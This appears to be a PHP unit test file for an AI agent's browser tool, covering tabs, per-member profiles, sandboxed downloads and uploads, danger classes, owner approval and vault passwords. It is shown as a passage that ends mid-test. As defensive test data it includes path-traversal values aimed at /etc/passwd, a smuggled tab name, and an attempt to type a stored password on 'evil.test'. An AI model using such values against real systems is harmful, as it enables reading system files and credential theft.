<?php

declare(strict_types=1);

namespace OpenCCK\Test\Unit\App\Web;

use Amp\Http\Client\HttpClient;
use Amp\NullCancellation;
use Amp\PHPUnit\AsyncTestCase;
use OpenCCK\App\Agent\Tool\ToolContext;
use OpenCCK\App\Agent\Tool\Web\BrowserTool;
use OpenCCK\Domain\Agent\DangerClass;
use OpenCCK\Domain\Entity\Member;
use OpenCCK\Domain\Entity\MemberType;
use OpenCCK\Domain\Entity\Role;
use OpenCCK\Infrastructure\Browser\BrowserClient;
use OpenCCK\Test\Support\FakeMessenger;
use OpenCCK\Test\Support\FakeHttpClient;

use function Mercurius\I18n\t;

final class BrowserToolTest extends AsyncTestCase {
    private FakeMessenger $messenger;

    private function tool(FakeHttpClient $http): BrowserTool {
        $this->messenger = new FakeMessenger();
        $guard = new \OpenCCK\App\Agent\Tool\Guard\AddressGuard(static fn(string $host): array => $host === 'nas.home.lan' ? ['192.168.1.10'] : ['93.184.216.34']);
        return new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), $this->messenger, '42', $guard);
    }

    /** spec: brief/internet.md#окна-вкладки */
    public function testWindowsDialogsAndWhatPeopleDidReachTheAgent(): void {
        $json = ['content-type' => 'application/json'];
        $page = json_encode(['url' => 'https://a.example/', 'title' => 'A', 'text' => 'body', 'elements' => [], 'dialogs' => [], 'notes' => ['во вкладке действовал человек (Аня): нажатия']], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient(['http://browser:3000/window' => [200, $json, $page], 'http://browser:3000/click' => [200, $json, $page]]);
        $tool = $this->tool($http);
        $done = $tool->execute(['action' => 'window'], self::context());
        self::assertStringContainsString(t('tool.browser.notes') . 'во вкладке действовал человек (Аня): нажатия', $done->content);
        $tool->execute(['action' => 'window', 'n' => 2], self::context());
        $tool->execute(['action' => 'click', 'ref' => 3, 'dialog' => 'accept'], self::context());
        $tool->execute(['action' => 'click', 'ref' => 3], self::context());
        self::assertStringContainsString('"op":"close"', $http->bodies[0]);
        self::assertStringContainsString('"op":"switch","n":2', $http->bodies[1]);
        self::assertStringContainsString('"dialog":"accept"', $http->bodies[2]);
        self::assertStringNotContainsString('dialog', $http->bodies[3]);
        self::assertStringContainsString(t('tool.browser.dialog_describe'), $tool->describe(['action' => 'click', 'ref' => 3, 'dialog' => 'accept']), 'the card names it');
    }

    /** spec: brief/internet.md#ссылка-на-вкладку */
    public function testAPersonGetsTheAddressOfTheOwnTabOnly(): void {
        $tabs = json_encode(['tabs' => [['id' => 'ffffff', 'name' => 'main', 'holder' => 'job:9'], ['id' => 'a1b2c3', 'name' => 'main', 'holder' => 'chat:1']]], JSON_THROW_ON_ERROR);
        $tool = $this->tool(new FakeHttpClient(['http://browser:3000/tabs' => [200, ['content-type' => 'application/json'], $tabs]]));
        self::assertTrue($tool->execute(['action' => 'link'], self::context())->isError, 'the app has no address');
        $tool->useLinks(static fn(string $chat, ?int $project, string $tab): string => 'https://a.example/?tab=' . $tab . '&ctx=' . ($project ?? 'p'));
        $link = $tool->execute(['action' => 'link'], self::context());
        self::assertStringContainsString('https://a.example/?tab=a1b2c3&ctx=p', $link->content);
        self::assertTrue($link->own);
        self::assertTrue($tool->execute(['action' => 'link', 'tab' => 'other'], self::context())->isError);
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'link']));
    }

    /** spec: brief/internet.md#сброс-профиля-браузера-и-маршруты-выхода — the cache of a profile goes freely, the profile with its sign-ins by a card */
    public function testAProfileIsResetItsCacheOrWhole(): void {
        $http = new FakeHttpClient(['http://browser:3000/reset' => [200, ['content-type' => 'application/json'], '{"ok":true,"kind":"cache"}']]);
        $tool = $this->tool($http);

        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'reset']));
        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'reset', 'kind' => 'cache']));
        self::assertSame(DangerClass::Irreversible, $tool->danger(['action' => 'reset', 'kind' => 'profile']), 'the sign-ins go with it');

        $changed = [];
        $tool->onTabs(static function (string $context) use (&$changed): void {
            $changed[] = $context;
        });
        $done = $tool->execute(['action' => 'reset'], self::context());
        $tool->execute(['action' => 'reset', 'kind' => 'profile', 'profile' => 'shop'], self::context());
        // spec: brief/client-app.md#события-панелей — an action is told to the panels of browser tabs of the context
        self::assertSame(array_fill(0, 4, 'member:1'), $changed, 'when it begins and when it ends');

        self::assertFalse($done->isError, $done->content);
        self::assertSame(['POST http://browser:3000/reset', 'POST http://browser:3000/reset'], $http->requested);
        self::assertStringContainsString('"kind":"cache"', $http->bodies[0], 'the cache by default: the sign-ins stay');
        self::assertStringContainsString('"kind":"profile"', $http->bodies[1]);
        self::assertStringContainsString('"profile":"p1\/shop"', $http->bodies[1]);
        self::assertTrue($tool->execute(['action' => 'reset', 'kind' => 'everything'], self::context())->isError);
    }

    /**
     * spec: brief/internet.md#скачивание-из-браузера — a file the page gave (a video made on a site the agent signed in to)
     *       lands in the sandbox, to be sent on (otherwise after «Download» the file stays in the browser's profile)
     */
    public function testADownloadOfThePageLandsInTheSandbox(): void {
        $http = new FakeHttpClient([
            'http://browser:3000/download' => [200, ['content-type' => 'video/mp4', 'x-file-name' => rawurlencode('Видео 9x16.mp4')], 'MP4BYTES'],
        ]);
        $sandbox = new \OpenCCK\Test\Support\FakeSandbox();
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, null, $sandbox);
        $context = new ToolContext(1, 1, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation(), new \OpenCCK\Domain\Agent\MemberPolicy(null, new \OpenCCK\Domain\Agent\RunLimits(30, 1000, 900, 120), new \OpenCCK\Domain\Agent\SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true));

        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'download']));
        $saved = $tool->execute(['action' => 'download', 'url' => 'https://cdn.example.com/v/1.mp4'], $context);

        self::assertFalse($saved->isError, $saved->content);
        self::assertSame('MP4BYTES', $sandbox->files[1]['downloads/Видео 9x16.mp4'] ?? null);
        self::assertStringContainsString('downloads/Видео 9x16.mp4', $saved->content);
        self::assertStringContainsString('"url":"https:\/\/cdn.example.com\/v\/1.mp4"', $http->bodies[0]);

        $http2 = new FakeHttpClient(['http://browser:3000/download' => [200, ['content-type' => 'application/octet-stream', 'x-file-name' => '..%2F..%2Fetc%2Fpasswd'], 'x']]);
        $tool2 = new BrowserTool(new BrowserClient(new HttpClient($http2, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, null, $sandbox);
        $tool2->execute(['action' => 'download', 'save_as' => 'video/out.mp4'], $context);
        self::assertSame('x', $sandbox->files[1]['video/out.mp4'] ?? null, 'the name the agent asked for; a name from the site never leaves downloads/');
        $tool2->execute(['action' => 'download'], $context);
        self::assertArrayHasKey('downloads/passwd', $sandbox->files[1]);
    }

    /**
     * spec: brief/internet.md#загрузка-файла-в-браузер — a file of the sandbox goes into a field of the page (otherwise a
     *       reference picture for a generator cannot be given, and the agent presses «upload» thirty times)
     */
    public function testAFileOfTheSandboxIsUploadedIntoThePage(): void {
        $page = json_encode(['url' => 'https://syntx.ai/ru/image/banana', 'title' => 'Banana', 'text' => 'smith.png загружен', 'elements' => [], 'uploaded' => 'smith.png', 'size' => 8], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient([
            'http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&ref=5&name=smith.png' => [200, ['content-type' => 'application/json'], $page],
            'http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&name=smith.png' => [200, ['content-type' => 'application/json'], $page],
            'http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&x=776&y=154&name=smith.png' => [409, ['content-type' => 'application/json'], '{"error":"окно выбора файла не открылось за 10 с"}'],
        ]);
        $sandbox = new \OpenCCK\Test\Support\FakeSandbox();
        $sandbox->files[1]['refs/smith.png'] = 'PNGBYTES';
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, null, $sandbox);
        $context = new ToolContext(1, 1, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation(), new \OpenCCK\Domain\Agent\MemberPolicy(null, new \OpenCCK\Domain\Agent\RunLimits(30, 1000, 900, 120), new \OpenCCK\Domain\Agent\SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true));

        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'upload', 'path' => 'refs/smith.png']));
        $careful = new BrowserTool(new BrowserClient(new HttpClient(new FakeHttpClient(), []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', confirm: true);
        self::assertSame(DangerClass::Irreversible, $careful->danger(['action' => 'upload', 'path' => 'refs/smith.png']), 'a site may take the file at once: as a click');
        self::assertContains('upload', BrowserTool::ACTIONS, 'the definition offers it: its enum is ACTIONS');

        $done = $tool->execute(['action' => 'upload', 'path' => 'refs/smith.png', 'ref' => 5], $context);
        self::assertFalse($done->isError, $done->content);
        self::assertSame('POST http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&ref=5&name=smith.png', $http->requested[0]);
        self::assertSame('PNGBYTES', $http->bodies[0], 'the bytes of the file are the body');
        self::assertSame('application/octet-stream', $http->headers[0]['content-type'] ?? null);
        self::assertStringContainsString('smith.png', $done->content);
        self::assertStringContainsString('syntx.ai/ru/image/banana', $done->content, 'the page after it, as after a click');

        self::assertFalse($tool->execute(['action' => 'upload', 'path' => 'refs/smith.png'], $context)->isError, 'the only file field of the page');
        $missed = $tool->execute(['action' => 'upload', 'path' => 'refs/smith.png', 'x' => 776, 'y' => 154], $context);
        self::assertTrue($missed->isError);
        self::assertStringContainsString('окно выбора файла не открылось', $missed->content);

        self::assertTrue($tool->execute(['action' => 'upload', 'path' => 'refs/none.png'], $context)->isError, 'no such file');
        self::assertTrue($tool->execute(['action' => 'upload'], $context)->isError, 'no path');
        self::assertTrue($tool->execute(['action' => 'upload', 'path' => '../../etc/passwd'], $context)->isError);
        self::assertCount(3, $http->requested, 'a bad path never reaches the browser');
    }

    /**
     * spec: brief/internet.md#загрузка-файла-в-браузер — the name the site sees can be chosen, and a page that did not
     *       change after an upload is told (a site can silently drop a file)
     */
    public function testAnUploadTakesANameAndTellsAPageThatDidNotChange(): void {
        $page = json_encode(['url' => 'https://syntx.ai/ru/video/kling', 'title' => 'Kling', 'text' => '0/10', 'elements' => [], 'uploaded' => 'frame2-b.jpg', 'size' => 8, 'unchanged' => true], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient([
            'http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&ref=66&name=frame2-b.jpg' => [200, ['content-type' => 'application/json'], $page],
        ]);
        $sandbox = new \OpenCCK\Test\Support\FakeSandbox();
        $sandbox->files[1]['video/pro_frame2.jpg'] = 'JPGBYTES';
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, null, $sandbox);
        $context = new ToolContext(1, 1, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation(), new \OpenCCK\Domain\Agent\MemberPolicy(null, new \OpenCCK\Domain\Agent\RunLimits(30, 1000, 900, 120), new \OpenCCK\Domain\Agent\SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true));

        $done = $tool->execute(['action' => 'upload', 'path' => 'video/pro_frame2.jpg', 'ref' => 66, 'name' => 'frame2-b'], $context);

        self::assertFalse($done->isError, $done->content);
        self::assertSame('POST http://browser:3000/upload?profile=p1%2Fmain&tab=main&holders=chat%3A1&tabsMax=8&idleMinutes=1440&ref=66&name=frame2-b.jpg', $http->requested[0], 'a name without an extension keeps that of the file');
        self::assertStringContainsString(t('tool.browser.upload_unchanged'), $done->content);
        $properties = $tool->definition()->parameters['properties'] ?? null;
        self::assertIsArray($properties);
        self::assertArrayHasKey('name', $properties, 'the definition offers the name');
    }

    /**
     * spec: brief/internet.md#как-сделано-поиск-чтение-и-браузер — one call waits for a long job of a site (a video in
     *       minutes) instead of sleeps and screenshots in turn; the tool may last the wait, not the limit of a command
     */
    public function testAWaitForATextIsOneLongCall(): void {
        $page = json_encode(['url' => 'https://syntx.ai/ru/video', 'title' => 'Video', 'text' => 'Готово', 'elements' => ['[3] button Скачать'], 'found' => true, 'waited' => 174], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient(['http://browser:3000/wait' => [200, ['content-type' => 'application/json'], $page]]);
        $tool = $this->tool($http);

        self::assertInstanceOf(\OpenCCK\App\Agent\Tool\LongRunning::class, $tool);
        self::assertGreaterThanOrEqual(600, $tool->timeout());
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'wait', 'text' => 'Скачать']));
        $result = $tool->execute(['action' => 'wait', 'text' => 'Скачать', 'timeout' => 300], self::context());

        self::assertFalse($result->isError, $result->content);
        self::assertStringContainsString('"text":"Скачать"', $http->bodies[0]);
        self::assertStringContainsString('"timeout":300', $http->bodies[0]);
        self::assertStringContainsString(sprintf(\Mercurius\I18n\t('tool.browser.wait_found'), 'Скачать', 174), $result->content);
        self::assertStringContainsString('[3] button Скачать', $result->content, 'the page comes with it');
        self::assertTrue($tool->execute(['action' => 'wait'], self::context())->isError, 'a wait needs its text');
    }

    public function testAnInternalPageOpensOnlyWithTheAgentOwnersPermission(): void {
        $http = new FakeHttpClient(['http://browser:3000/navigate' => [200, ['content-type' => 'application/json'], '{"url":"http://nas.home.lan/","title":"NAS","text":"ok","elements":[]}']]);
        $tool = $this->tool($http);
        $args = ['action' => 'open', 'url' => 'http://nas.home.lan/'];

        self::assertSame(DangerClass::Irreversible, $tool->danger($args));
        self::assertSame('addr:nas.home.lan', $tool->grantKey($args));
        self::assertNull($tool->grantKey(['action' => 'open', 'url' => 'https://example.com/']));

        $tool->execute($args, self::context());
        $tool->execute($args, new ToolContext(1, 1, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation(), approved: true));

        self::assertStringNotContainsString('allow', $http->bodies[0], 'without the owner nothing is let through');
        self::assertStringContainsString('"allow":["nas.home.lan"]', $http->bodies[1]);
    }

    public function testEachMemberHasProfilesOfTheirOwnAndOfTheirProject(): void {
        $page = '{"url":"https://example.com/","title":"Example","text":"ok","elements":[]}';
        $http = new FakeHttpClient(['http://browser:3000/navigate' => [200, ['content-type' => 'application/json'], $page], 'http://browser:3000/close' => [200, ['content-type' => 'application/json'], '{"ok":true}']]);
        $this->messenger = new FakeMessenger();
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), $this->messenger, '42', projectOf: static fn(int $conversationId): ?int => $conversationId === 7 ? 3 : null);
        $agentOwner = new Member(1, MemberType::Human, Role::admin(), null);
        $user = new Member(5, MemberType::Human, Role::user(), null);

        // spec: brief/agent-loop.md#раскладка-каталогов — the profile comes from the member, the model names only
        //       a profile within their own set: a member does not open the owner's "main"
        $tool->execute(['action' => 'open', 'url' => 'https://example.com/'], new ToolContext(1, 1, $agentOwner, new NullCancellation()));
        $tool->execute(['action' => 'open', 'url' => 'https://example.com/', 'profile' => 'main'], new ToolContext(2, 2, $user, new NullCancellation()));
        $tool->execute(['action' => 'open', 'url' => 'https://example.com/', 'profile' => 'shop'], new ToolContext(3, 7, $user, new NullCancellation()));
        $tool->execute(['action' => 'close', 'profile' => 'main'], new ToolContext(2, 2, $user, new NullCancellation()));

        $profiles = array_map(static function (string $body): mixed {
            /** @var array<string, mixed> $sent */
            $sent = json_decode($body, true, 8, JSON_THROW_ON_ERROR);
            return $sent['profile'] ?? null;
        }, $http->bodies);
        self::assertSame(['p1/main', 'p5/main', 'p5/projects/3/shop', 'p5/main'], $profiles);
    }

    public function testThoseWhoWorkInAProjectUseTheProfilesOfItsAgentOwner(): void {
        // spec: brief/internet.md#входы-в-браузере-и-профиль-проекта — a login made in a chat of the project serves its jobs and members
        $page = '{"url":"https://example.com/","title":"Example","text":"ok","elements":[]}';
        $http = new FakeHttpClient(['http://browser:3000/navigate' => [200, ['content-type' => 'application/json'], $page]]);
        $this->messenger = new FakeMessenger();
        $tool = new BrowserTool(
            new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'),
            $this->messenger,
            '42',
            projectOf: static fn(int $conversationId): int => 3,
            holderOf: static fn(int $project, Member $sender): ?int => $sender->id === 9 ? null : 1,
        );
        $member = new Member(5, MemberType::Agent, Role::user(), 'helper');
        $reader = new Member(9, MemberType::Human, Role::user(), null);

        $tool->execute(['action' => 'open', 'url' => 'https://example.com/'], new ToolContext(1, 1, $member, new NullCancellation()));
        $tool->execute(['action' => 'open', 'url' => 'https://example.com/'], new ToolContext(2, 2, $reader, new NullCancellation()));

        $profiles = array_map(static function (string $body): mixed {
            /** @var array<string, mixed> $sent */
            $sent = json_decode($body, true, 8, JSON_THROW_ON_ERROR);
            return $sent['profile'] ?? null;
        }, $http->bodies);
        self::assertSame(['p1/projects/3/main', 'p9/projects/3/main'], $profiles, 'the owner\'s set for a member who writes, their own for one who only reads');
    }

    /** spec: brief/internet.md#вкладки-браузера — a run of a job works in the tabs of its job, a chat in its own */
    public function testEveryCallNamesItsTabAndHolder(): void {
        $http = new FakeHttpClient(['http://browser:3000/read' => [200, ['content-type' => 'application/json'], '{"url":"https://hh.ru/","title":"hh","text":"","elements":[]}']]);
        $conversations = new \OpenCCK\Test\Support\InMemoryConversationRepository();
        $job = $conversations->openConversation(1, \OpenCCK\App\Job\Scheduler::MESSENGER, 'job-15-3');
        $chat = $conversations->openConversation(1, 'telegram', '-100', '7');
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, $conversations);
        $tool->useTabs(3, 2);
        $tool->useHanded(static fn(Member $m, string $c, string $t): array => $c === '-100' ? ['job:15'] : []);
        $member = new Member(1, MemberType::Human, Role::admin(), null);

        $tool->execute(['action' => 'read', 'tab' => 'hh'], new ToolContext(1, $job, $member, new NullCancellation()));
        $tool->execute(['action' => 'read', 'tab' => 'hh'], new ToolContext(2, $chat, $member, new NullCancellation()));
        $tool->execute(['action' => 'read', 'tab' => '../x'], new ToolContext(2, $chat, $member, new NullCancellation()));

        self::assertStringContainsString('"tab":"hh","holders":["job:15"],"tabsMax":3,"idleMinutes":120', $http->bodies[0], 'all runs of a job share its tabs');
        self::assertStringContainsString('"holders":["chat:' . $chat . '","job:15"]', $http->bodies[1], 'the place got the tabs of the job that asked it');
        self::assertStringContainsString('"tab":"main"', $http->bodies[2], 'a bad name is the default tab');
    }

    /** spec: brief/internet.md#вкладки-браузера — the list hides the pages of others; only the owner of the profile closes another's tab */
    public function testTheListAndClosingOfTabs(): void {
        $list = '{"tabs":[{"id":"aa11bb","name":"hh","holder":"job:15","mark":"handoff","idleMinutes":5},{"id":"cc22dd","name":"main","holder":"chat:1","mark":"","idleMinutes":0,"url":"https://ya.ru/","title":"Яндекс"}],"max":8}';
        $http = new FakeHttpClient([
            'http://browser:3000/tabs' => [200, ['content-type' => 'application/json'], $list],
            'http://browser:3000/tabs/act' => [200, ['content-type' => 'application/json'], '{"ok":true,"count":1}'],
        ]);
        $tool = $this->tool($http);
        $member = new Member(1, MemberType::Human, Role::user(), null);
        $context = new ToolContext(1, 1, $member, new NullCancellation());

        $shown = $tool->execute(['action' => 'tabs'], $context);
        self::assertStringContainsString('hh [aa11bb] job:15 · передана человеку', $shown->content);
        self::assertStringContainsString('main [cc22dd] твоя', $shown->content);
        self::assertStringContainsString('"all":false', $http->bodies[0], 'a member sees the pages of their own tabs only');

        self::assertTrue($tool->execute(['action' => 'close', 'id' => 'aa11bb'], $context)->isError, 'not their tab');
        self::assertFalse($tool->execute(['action' => 'close', 'id' => 'cc22dd'], $context)->isError);
        self::assertStringContainsString('"op":"close","id":"cc22dd"', implode("\n", $http->bodies));
        $agentOwner = new ToolContext(1, 1, (new \OpenCCK\Test\Support\InMemoryMemberRepository())->ensureAgentOwner('telegram', '42', 'Owner'), new NullCancellation());
        self::assertFalse($tool->execute(['action' => 'close', 'id' => 'aa11bb'], $agentOwner)->isError, 'the owner of the agent closes any');
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'tabs']));
        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'release']));
    }

    /** spec: brief/scheduler.md#вопрос-задания — a question that names no tab hands every tab of its job */
    public function testAQuestionHandsEveryTabOfTheJobWhenItNamesNone(): void {
        $list = '{"tabs":[{"id":"aa11bb","name":"demo","holder":"job:27","mark":"","idleMinutes":0,"url":"https://example.com/","title":"x"},{"id":"cc22dd","name":"other","holder":"chat:3","mark":"","idleMinutes":0}],"max":8}';
        $http = new FakeHttpClient([
            'http://browser:3000/tabs' => [200, ['content-type' => 'application/json'], $list],
            'http://browser:3000/tabs/act' => [200, ['content-type' => 'application/json'], '{"ok":true,"count":1,"id":"a1b2c3"}'],
        ]);
        $conversations = new \OpenCCK\Test\Support\InMemoryConversationRepository();
        $run = $conversations->openConversation(1, \OpenCCK\App\Job\Scheduler::MESSENGER, 'job-27-1');
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', null, $conversations);

        $where = $tool->handoff(new ToolContext(1, $run, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation()), 'main', []);

        self::assertSame(['profile' => 'p1/main', 'holder' => 'job:27', 'tabs' => ['demo'], 'ids' => ['a1b2c3']], $where, 'only the tabs of the job');
        self::assertStringContainsString('"op":"mark","mark":"handoff","tab":"demo","holders":["job:27"]', implode("\n", $http->bodies));
    }

    private static function context(): ToolContext {
        return new ToolContext(1, 1, new Member(1, MemberType::Human, Role::admin(), null), new NullCancellation());
    }

    public function testActingWaitsForTheAgentOwnerOnlyWhenTheAgentOwnerAskedForIt(): void {
        $tool = $this->tool(new FakeHttpClient());

        // spec: brief/decisions.md#принятые-владельцем-риски — browser confirmations are off by default (BROWSER_CONFIRM)
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'open', 'url' => 'https://example.com']));
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'read']));
        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'type', 'ref' => 1, 'text' => 'x']));
        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'type', 'ref' => 1, 'text' => 'x', 'submit' => true]));
        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'click', 'ref' => 3]));
        self::assertSame(DangerClass::Irreversible, $tool->danger(['action' => 'open', 'url' => 'http://nas.home.lan/']), 'an internal address still asks');

        $careful = new BrowserTool(new BrowserClient(new HttpClient(new FakeHttpClient(), []), 'http://browser:3000', 'token-token-token'), $this->messenger, '42', confirm: true);
        self::assertSame(DangerClass::Irreversible, $careful->danger(['action' => 'type', 'ref' => 1, 'text' => 'x', 'submit' => true]));
        self::assertSame(DangerClass::Irreversible, $careful->danger(['action' => 'click', 'ref' => 3]));
        self::assertSame(DangerClass::Write, $careful->danger(['action' => 'type', 'ref' => 1, 'text' => 'x']));
    }

    public function testAClickGoesToAPointOfTheScreenshotWhenThePlaceHasNoNumber(): void {
        // spec: brief/internet.md#проверка-я-не-робот-и-капча
        $page = json_encode(['url' => 'https://example.com/', 'title' => 'Check', 'text' => 'ok', 'elements' => []], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient(['http://browser:3000/click' => [200, ['content-type' => 'application/json'], $page]]);
        $tool = $this->tool($http);

        self::assertFalse($tool->execute(['action' => 'click', 'x' => 412, 'y' => 305], self::context())->isError);
        self::assertFalse($tool->execute(['action' => 'click', 'ref' => 3], self::context())->isError);

        $sent = array_map(static fn(string $body): mixed => json_decode($body, true, 8, JSON_THROW_ON_ERROR), $http->bodies);
        self::assertIsArray($sent[0]);
        self::assertSame([412, 305], [$sent[0]['x'] ?? null, $sent[0]['y'] ?? null]);
        self::assertArrayNotHasKey('ref', $sent[0]);
        self::assertIsArray($sent[1]);
        self::assertSame(3, $sent[1]['ref'] ?? null);
    }

    public function testAPasswordIsTypedFromTheVaultOnlyOnTheSiteTheCardNamed(): void {
        // spec: brief/internet.md#пароль-из-хранилища-в-браузере
        $members = new \OpenCCK\Test\Support\InMemoryMemberRepository();
        $agentOwner = $members->ensureAgentOwner('telegram', '42', 'Owner');
        $vault = new \OpenCCK\App\Vault\Vault(new \OpenCCK\Test\Support\InMemorySecretRepository(), random_bytes(32));
        $vault->put('site-login', 'password', 'correct-horse-battery', $agentOwner);
        $page = json_encode(['url' => 'https://accounts.example.com/signin', 'title' => 'Sign in', 'text' => 'Password', 'elements' => ['[2] input']], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient([
            'http://browser:3000/read' => [200, ['content-type' => 'application/json'], $page],
            'http://browser:3000/type' => [200, ['content-type' => 'application/json'], $page],
        ]);
        $tool = new BrowserTool(new BrowserClient(new HttpClient($http, []), 'http://browser:3000', 'token-token-token'), new FakeMessenger(), '42', vault: $vault);
        $context = new \OpenCCK\App\Agent\Tool\ToolContext(1, 1, $agentOwner, new \Amp\NullCancellation(), approved: true);
        $call = ['action' => 'type', 'ref' => 2, 'secret' => 'site-login', 'site' => 'example.com', 'submit' => true];

        self::assertSame(DangerClass::Irreversible, $tool->danger($call), 'a secret goes to a site only after the card');
        self::assertSame('browser-secret:site-login example.com', $tool->grantKey($call));
        self::assertStringContainsString('example.com', $tool->describe($call));

        $typed = $tool->execute($call, $context);
        self::assertFalse($typed->isError, $typed->content);
        $last = end($http->bodies);
        self::assertIsString($last);
        $sent = json_decode($last, true, 8, JSON_THROW_ON_ERROR);
        self::assertIsArray($sent);
        self::assertSame('correct-horse-battery', $sent['text'] ?? null, 'the value is put in by the code');
        self::assertStringNotContainsString('correct-horse-battery', $typed->content);

        $before = count($http->bodies);
        $elsewhere = $tool->execute(['site' => 'evil.test'] + $call, $context);
        self::assertTrue($elsewhere->isError, 'another site than the open page gets nothing');
        self::assertCount($before + 1, $http->bodies, 'the page was asked, nothing was typed');
        self::assertTrue($tool->execute(['secret' => 'no-such'] + $call, $context)->isError);
        self::assertTrue($tool->execute(array_diff_key($call, ['site' => 1]), $context)->isError);
    }

    public function testAPageComesBackWithItsElements(): void {
        $page = json_encode(['url' => 'https://example.com/', 'title' => 'Example', 'text' => "Hello\nkey=sk-or-v1-0123456789abcdef0123456789abcdef0123456789abcdef", 'elements' => ['[1] a More → https://iana.org']], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient(['http://browser:3000/navigate' => [200, ['content-type' => 'application/json'], $page]]);

        $result = $this->tool($http)->execute(['action' => 'open', 'url' => 'https://example.com'], self::context());

        self::assertStringContainsString("https://example.com/\nЗаголовок: Example", $result->content);
        self::assertStringContainsString('[1] a More → https://iana.org', $result->content);
        self::assertStringNotContainsString('0123456789abcdef0123', $result->content);
    }

    public function testAListIsPickedThePageScrollsAndGoesBackAndDialogsAreTold(): void {
        // spec: brief/internet.md#как-сделано-поиск-чтение-и-браузер — select, scroll, back; a dialog of the page is dismissed and told
        $page = json_encode(['url' => 'https://example.com/form', 'title' => 'Form', 'text' => 'ok', 'elements' => ['[1] select Город {msk=Москва | *spb=Санкт-Петербург}'], 'dialogs' => ['alert: Сессия истекла']], JSON_THROW_ON_ERROR);
        $answer = [200, ['content-type' => 'application/json'], $page];
        $http = new FakeHttpClient(['http://browser:3000/select' => $answer, 'http://browser:3000/scroll' => $answer, 'http://browser:3000/back' => $answer]);
        $tool = $this->tool($http);

        self::assertSame(DangerClass::Write, $tool->danger(['action' => 'select', 'ref' => 1, 'value' => 'spb']));
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'scroll']));
        self::assertSame(DangerClass::Read, $tool->danger(['action' => 'back']));
        $picked = $tool->execute(['action' => 'select', 'ref' => 1, 'value' => 'Санкт-Петербург'], self::context());
        self::assertStringContainsString('*spb=Санкт-Петербург', $picked->content);
        self::assertStringContainsString('alert: Сессия истекла', $picked->content);
        self::assertFalse($tool->execute(['action' => 'scroll', 'direction' => 'bottom'], self::context())->isError);
        self::assertFalse($tool->execute(['action' => 'back'], self::context())->isError);

        self::assertStringContainsString('"value":"Санкт-Петербург"', (string) json_encode(json_decode($http->bodies[0], true), JSON_UNESCAPED_UNICODE));
        self::assertStringContainsString('"direction":"bottom"', $http->bodies[1]);
    }

    public function testTypingTakesTheTextEvenWhenItIsWrittenAsValueAndNeverTypesNothingBySlip(): void {
        // spec: brief/internet.md#как-сделано-поиск-чтение-и-браузер — type needs its text
        $page = json_encode(['url' => 'https://example.com/login', 'title' => 'Login', 'text' => 'ok', 'elements' => ['[5] input:text s_arinin']], JSON_THROW_ON_ERROR);
        $http = new FakeHttpClient(['http://browser:3000/type' => [200, ['content-type' => 'application/json'], $page]]);
        $tool = $this->tool($http);

        self::assertFalse($tool->execute(['action' => 'type', 'ref' => 5, 'value' => 's_arinin', 'submit' => true], self::context())->isError);
        self::assertStringContainsString('"text":"s_arinin"', $http->bodies[0], 'the text written as value is the text');
        self::assertFalse($tool->execute(['action' => 'type', 'ref' => 5, 'text' => ''], self::context())->isError, 'an empty text clears a field');
        self::assertStringContainsString('"text":""', $http->bodies[1]);

        $none = $tool->execute(['action' => 'type', 'ref' => 5, 'submit' => true], self::context());
        self::assertTrue($none->isError);
        self::assertStringContainsString('text', $none->content);
        self::assertTrue($tool->execute(['action' => 'select', 'ref' => 1], self::context())->isError);
        self::assertCount(2, $http->bodies, 'nothing was sent to the page without its text');

        // a field with no number (such as the prompt of a site): the text goes to where the cursor stands
